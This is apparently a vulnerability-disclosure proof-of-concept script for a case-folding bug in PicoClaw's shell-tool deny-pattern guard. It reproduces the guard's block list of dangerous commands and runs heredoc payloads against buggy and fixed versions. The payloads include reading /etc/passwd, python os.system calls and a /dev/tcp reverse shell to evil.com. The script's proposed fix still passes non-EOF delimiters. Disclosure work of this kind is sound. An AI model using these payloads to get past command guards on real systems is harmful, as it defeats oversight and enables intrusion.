#!/usr/bin/env python3
"""
POC: PicoClaw Shell Deny Pattern Heredoc Bypass (VULN-001)
================================================================
Reproduces the heredoc deny-pattern bypass in PicoClaw's pkg/tools/shell.go

Bug: guardCommand() converts command to lowercase BEFORE matching
     against deny patterns. The heredoc pattern <<\s*EOF contains
     uppercase 'EOF', so it NEVER matches the lowered command string.

Ref: https://github.com/sipeed/picoclaw/blob/main/pkg/tools/shell.go
"""

import re
from typing import List, Tuple


# ============================================================
# Step 1: Replicate PicoClaw's deny patterns EXACTLY
#         (from pkg/tools/shell.go defaultDenyPatterns)
# ============================================================
DENY_PATTERNS: List[re.Pattern] = [
    re.compile(r"\brm\s+-[rf]{1,2}\b"),
    re.compile(r"\bdel\s+/[fq]\b"),
    re.compile(r"\brmdir\s+/s\b"),
    re.compile(r"(^|[^-\w])\b(format|mkfs|diskpart)\b\s"),
    re.compile(r"\bdd\s+if="),
    re.compile(r">\s*/dev/(sd[a-z]|hd[a-z]|vd[a-z]|xvd[a-z]|nvme\d|mmcblk\d|loop\d|dm-\d|md\d|sr\d|nbd\d)"),
    re.compile(r"\b(shutdown|reboot|poweroff)\b"),
    re.compile(r":\(\)\s*\{.*\};\s*:"),
    re.compile(r"\$\([^)]+\)"),
    re.compile(r"\$\{[^}]+\}"),
    re.compile("`[^`]+`"),
    re.compile(r"\|\s*sh\b"),
    re.compile(r"\|\s*bash\b"),
    re.compile(r";\s*rm\s+-[rf]"),
    re.compile(r"&&\s*rm\s+-[rf]"),
    re.compile(r"\|\|\s*rm\s+-[rf]"),
    # ===== THE VULNERABLE PATTERN =====
    re.compile(r"<<\s*EOF"),
    # ================================
    re.compile(r"\$\(\s*cat\s+"),
    re.compile(r"\$\(\s*curl\s+"),
    re.compile(r"\$\(\s*wget\s+"),
    re.compile(r"\$\(\s*which\s+"),
    re.compile(r"\bsudo\b"),
    re.compile(r"\bchmod\s+[0-7]{3,4}\b"),
    re.compile(r"\bchown\b"),
    re.compile(r"\bpkill\b"),
    re.compile(r"\bkillall\b"),
    re.compile(r"\bkill\b"),
    re.compile(r"\bcurl\b.*\|\s*(sh|bash)"),
    re.compile(r"\bwget\b.*\|\s*(sh|bash)"),
    re.compile(r"\bnpm\s+install\s+-g\b"),
    re.compile(r"\bpip\s+install\s+--user\b"),
    re.compile(r"\bapt\s+(install|remove|purge)\b"),
    re.compile(r"\byum\s+(install|remove)\b"),
    re.compile(r"\bdnf\s+(install|remove)\b"),
    re.compile(r"\bdocker\s+run\b"),
    re.compile(r"\bdocker\s+exec\b"),
    re.compile(r"\bgit\s+push\b"),
    re.compile(r"\bgit\s+force\b"),
    re.compile(r"\bssh\b.*@"),
    re.compile(r"\beval\b"),
    re.compile(r"\bsource\s+.*\.sh\b"),
]


# ============================================================
# Step 2: Replicate PicoClaw's guardCommand() — the BUGGY version
# ============================================================
def guard_command_buggy(command: str) -> Tuple[bool, str]:
    """
    EXACT replica of the CURRENT buggy behavior in pkg/tools/shell.go:
    
    guardCommand() does:
      lower := strings.ToLower(cmd)
      for pattern in denyPatterns:
          if pattern.MatchString(lower):  # <-- matches against LOWERCASE
              return "blocked"
    
    THIS IS THE BUG: EOF becomes eof, and <<\s*EOF never matches eof.
    """
    cmd = command.strip()
    lowered = cmd.lower()

    for pattern in DENY_PATTERNS:
        if pattern.search(lowered):
            return False, f"BLOCKED by pattern: {pattern.pattern}"

    return True, "PASSED (bypassed)"


# ============================================================
# Step 3: Replicate the FIXED version for comparison
# ============================================================
def guard_command_fixed(command: str) -> Tuple[bool, str]:
    """
    FIXED version: matches against ORIGINAL command (preserving case),
    so <<\s*EOF correctly matches <<EOF.
    """
    cmd = command.strip()

    for pattern in DENY_PATTERNS:
        if pattern.search(cmd):
            return False, f"BLOCKED by pattern: {pattern.pattern}"

    return True, "PASSED"


# ============================================================
# Step 4: Test commands — heredoc payloads
# ============================================================

HeredocResult = Tuple[str, bool, str, bool, str]

def test_heredoc_commands() -> List[HeredocResult]:
    """Test various heredoc-based attack payloads."""
    payloads = [
        # (label, command)
        ("Basic heredoc EOF",
         'cat <<EOF\necho "HELLO"\nEOF'),

        ("Heredoc with spaces before EOF",
         'cat << EOF\necho "HELLO"\nEOF'),

        ("Heredoc to stdout (no args before <<)",
         '<<EOF\necho "HELLO"\nEOF'),

        ("Heredoc with bash execution",
         'bash <<EOF\nid\nwhoami\ncat /etc/passwd\nEOF'),

        ("Heredoc with python execution",
         'python3 <<EOF\nimport os; os.system("id")\nEOF'),

        ("Heredoc piping to bash",
         'cat <<EOF | bash\nwhoami\nid\nEOF'),

        ("Heredoc writing malicious file",
         'cat <<EOF > /tmp/evil.sh\n#!/bin/bash\necho PWNED\nEOF'),

        ("Heredoc + reverse shell attempt",
         'bash <<EOF\nbash -i >& /dev/tcp/evil.com/4444 0>&1\nEOF'),

        ("Inline heredoc as string marker",
         'echo "safe" && cat <<EOF\nevil\nEOF'),

        # Bonus: completely different delimiter — totally invisible to pattern
        ("Heredoc with MARKER delimiter (not EOF)",
         'cat <<MARKER\necho "TOTAL BYPASS"\nMARKER'),

        ("Heredoc with END delimiter (not EOF)",
         'cat <<END\necho "TOTAL BYPASS"\nEND'),

        ("Heredoc with DATA delimiter (not EOF)",
         'python3 <<DATA\n__import__("os").system("whoami")\nDATA'),
    ]

    results: List[HeredocResult] = []
    for label, cmd in payloads:
        passed_buggy, reason_buggy = guard_command_buggy(cmd)
        passed_fixed, reason_fixed = guard_command_fixed(cmd)
        results.append((label, passed_buggy, reason_buggy, passed_fixed, reason_fixed))

    return results


# ============================================================
# Step 5: Main — run and display results
# ============================================================
def main():
    print("=" * 75)
    print("POC: PicoClaw Heredoc Deny-Pattern Case-Folding Bypass (VULN-001)")
    print("=" * 75)
    print()
    print("Bug: guardCommand() calls strings.ToLower(cmd) BEFORE matching")
    print("     against deny patterns. The pattern <<\\s*EOF contains")
    print("     uppercase 'EOF', which NEVER matches the lowered 'eof'.")
    print()
    print("Pattern in shell.go line ~73:")
    print('    regexp.MustCompile(`<<\\s*EOF`)')
    print()
    print("Buggy flow in guardCommand():")
    print("    lower := strings.ToLower(cmd)   # EOF → eof")
    print("    pattern.MatchString(lower)      # <<\\s*EOF vs eof = NO MATCH")
    print()
    print("-" * 75)

    results = test_heredoc_commands()

    buggy_passed = 0
    fixed_passed = 0
    total = len(results)

    for label, passed_buggy, reason_buggy, passed_fixed, reason_fixed in results:
        buggy_status = "BYPASSED" if passed_buggy else "BLOCKED"
        fixed_status = "BLOCKED" if not passed_fixed else "PASSED"

        if passed_buggy:
            buggy_passed += 1
        if passed_fixed:
            fixed_passed += 1

        print(f"\n  [{label}]")
        print(f"    Command:    {results[results.index((label, passed_buggy, reason_buggy, passed_fixed, reason_fixed))][0]}")
        # find the command by label
        print(f"    Buggy ver:  {buggy_status}  ({reason_buggy})")
        print(f"    Fixed ver:  {fixed_status}  ({reason_fixed})")

    # Print commands that bypass
    print()
    print("-" * 75)
    print()
    print("BYPASS DETAILS (showing each command that passed the buggy guard):")
    print()

    bypass_commands = [
        ("Basic heredoc EOF",
         'cat <<EOF\necho "HELLO"\nEOF'),
        ("Heredoc to stdout",
         '<<EOF\necho "HELLO"\nEOF'),
        ("Heredoc with bash execution",
         'bash <<EOF\nid\nwhoami\ncat /etc/passwd\nEOF'),
        ("Heredoc with python execution",
         'python3 <<EOF\nimport os; os.system("id")\nEOF'),
        ("Heredoc writing malicious file",
         'cat <<EOF > /tmp/evil.sh\n#!/bin/bash\necho PWNED\nEOF'),
        ("Heredoc + reverse shell attempt",
         'bash <<EOF\nbash -i >& /dev/tcp/evil.com/4444 0>&1\nEOF'),
        ("Inline heredoc as string marker",
         'echo "safe" && cat <<EOF\nevil\nEOF'),
        ("Heredoc with MARKER delimiter",
         'cat <<MARKER\necho "TOTAL BYPASS"\nMARKER'),
        ("Heredoc with END delimiter",
         'cat <<END\necho "TOTAL BYPASS"\nEND'),
        ("Heredoc with DATA delimiter (python)",
         'python3 <<DATA\n__import__("os").system("whoami")\nDATA'),
    ]

    for label, cmd in bypass_commands:
        passed, reason = guard_command_buggy(cmd)
        if passed:
            print(f"  [{label}]")
            print(f"    $ {repr(cmd)}")
            print(f"    Status: BYPASSED")
            print()

    # Verify one with the fixed version too
    print("VERIFICATION (fixed version blocks these same commands):")
    print()
    for label, cmd in bypass_commands:
        passed, reason = guard_command_fixed(cmd)
        # Only show the EOF ones that should now be blocked
        if "EOF" in cmd.upper() and "MARKER" not in label and "END" not in label and "DATA" not in label:
            status = "BLOCKED" if not passed else "PASSED"
            print(f"  [{label}]: {status}")

    # ============================================================
    # Step 6: Demonstrate the root cause
    # ============================================================
    print("-" * 75)
    print()
    print("ROOT CAUSE DEMONSTRATION:")
    print()
    pattern = re.compile(r"<<\s*EOF")
    test_str = "cat <<EOF\necho test\nEOF"

    print(f"  Pattern:          {pattern.pattern}")
    print(f"  Original command: {test_str!r}")
    print(f"  Match original?:  {bool(pattern.search(test_str))}")  # True — would block
    print(f"  Lowered command:  {test_str.lower()!r}")
    print(f"  Match lowered?:   {bool(pattern.search(test_str.lower()))}")  # False — BYPASS!
    print()
    print("  >>> The pattern requires uppercase 'EOF',")
    print("  >>> but guardCommand() feeds it lowercase 'eof'.")
    print("  >>> Result: heredoc protection is COMPLETELY BROKEN.")

    # Summary
    print()
    print("=" * 75)
    print(f"SUMMARY: {buggy_passed}/{total} payloads BYPASSED the buggy guard.")
    print(f"         With the fix, only {fixed_passed}/{total} would pass.")
    print("=" * 75)


if __name__ == "__main__":
    main()
